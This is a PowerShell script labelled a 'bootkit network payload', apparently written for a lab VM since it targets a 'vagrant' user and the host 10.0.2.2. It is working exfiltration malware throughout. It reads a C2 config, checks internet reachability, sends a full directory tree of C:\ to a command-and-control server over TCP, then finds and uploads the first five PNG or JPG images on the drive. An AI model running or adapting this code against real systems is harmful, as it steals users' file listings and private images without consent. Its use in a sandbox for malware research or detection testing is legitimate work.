$ErrorActionPreference = 'Continue'

$server = '10.0.2.2'
$port   = 4444
$filePort = 8083
$cfg = 'C:\hives\c2.conf'
if (Test-Path $cfg) {
    foreach ($line in Get-Content $cfg) {
        if ($line -match '^\s*server\s*=\s*(.+?)\s*$') { $server = $Matches[1] }
        if ($line -match '^\s*port\s*=\s*(\d+)')       { $port   = [int]$Matches[1] }
        if ($line -match '^\s*fileport\s*=\s*(\d+)')   { $filePort = [int]$Matches[1] }
    }
}

$desk = 'C:\Users\vagrant\Desktop'
if (-not (Test-Path $desk)) { $desk = "$env:PUBLIC\Desktop" }
$log = Join-Path $desk 'bootkit_network_log.txt'
function L($m) { "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss') $m" | Out-File -Append -Encoding utf8 $log }

L "=== bootkit network payload START (user=$env:USERNAME host=$env:COMPUTERNAME server=${server}:$port) ==="

$c1 = New-Object System.Net.Sockets.TcpClient
try {
    $iar = $c1.BeginConnect('8.8.8.8', 53, $null, $null)
    if ($iar.AsyncWaitHandle.WaitOne(5000)) { $c1.EndConnect($iar); L "NET 8.8.8.8:53 CONNECT OK"; $c1.Close() }
    else { L "NET 8.8.8.8:53 CONNECT TIMEOUT" }
} catch { L ("NET 8.8.8.8:53 CONNECT FAIL: " + $_.Exception.Message) }

# ---- 1) send tree of C:\ ----
$client = $null
$connected = $false
try {
    $client = New-Object System.Net.Sockets.TcpClient
    $iar = $client.BeginConnect($server, $port, $null, $null)
    if ($iar.AsyncWaitHandle.WaitOne(6000)) {
        $client.EndConnect($iar)
        $connected = $true
        L "C2 ${server}:$port CONNECT OK"
    } else {
        L "C2 ${server}:$port CONNECT TIMEOUT"
    }
} catch { L ("C2 CONNECT FAIL: " + $_.Exception.Message) }

if ($connected -and $client) {
    try {
        $tmp = Join-Path $env:TEMP 'bk_tree.txt'
        L "Generating tree of C:\ ..."
        & cmd.exe /c "tree C:\ /F /A" 2>&1 | Out-File -Encoding ascii $tmp
        if (Test-Path $tmp) {
            $data = [System.IO.File]::ReadAllBytes($tmp)
            L "TREE generated: $($data.Length) bytes"
            $s = $client.GetStream()
            $s.Write($data, 0, $data.Length)
            $s.Flush()
            L "SENT $($data.Length) bytes to C2 ${server}:$port"
        } else { L "TREE generation FAILED (no file)" }
    } catch { L ("SEND FAIL: " + $_.Exception.Message) }
    finally { try { $client.Close() } catch {} }
}

# ---- 2) exfiltrate first 5 png/jpg images ----
try {
    $imgs = Get-ChildItem -Path 'C:\*' -Recurse -Force -Include '*.png','*.jpg','*.jpeg' -ErrorAction SilentlyContinue |
            Where-Object { -not $_.PSIsContainer } | Select-Object -First 5
    L "IMAGES found: $($imgs.Count)"
    foreach ($img in $imgs) {
        try {
            $bytes = [System.IO.File]::ReadAllBytes($img.FullName)
            $fc = New-Object System.Net.Sockets.TcpClient
            $iar = $fc.BeginConnect($server, $filePort, $null, $null)
            if (-not $iar.AsyncWaitHandle.WaitOne(5000)) { $fc.Close(); L "IMG connect TIMEOUT $($img.FullName)"; continue }
            $fc.EndConnect($iar)
            $fs = $fc.GetStream()
            $hdr = "FILE|$($img.Name)|$($bytes.Length)`n"
            $hb = [System.Text.Encoding]::UTF8.GetBytes($hdr)
            $fs.Write($hb, 0, $hb.Length)
            $fs.Write($bytes, 0, $bytes.Length)
            $fs.Flush()
            $fc.Close()
            L "IMG SENT $($img.FullName) ($($bytes.Length) B) to ${server}:$filePort"
        } catch { L ("IMG SEND FAIL $($img.FullName): " + $_.Exception.Message) }
    }
} catch { L ("IMAGE SEARCH FAIL: " + $_.Exception.Message) }

L "=== bootkit network payload END ==="
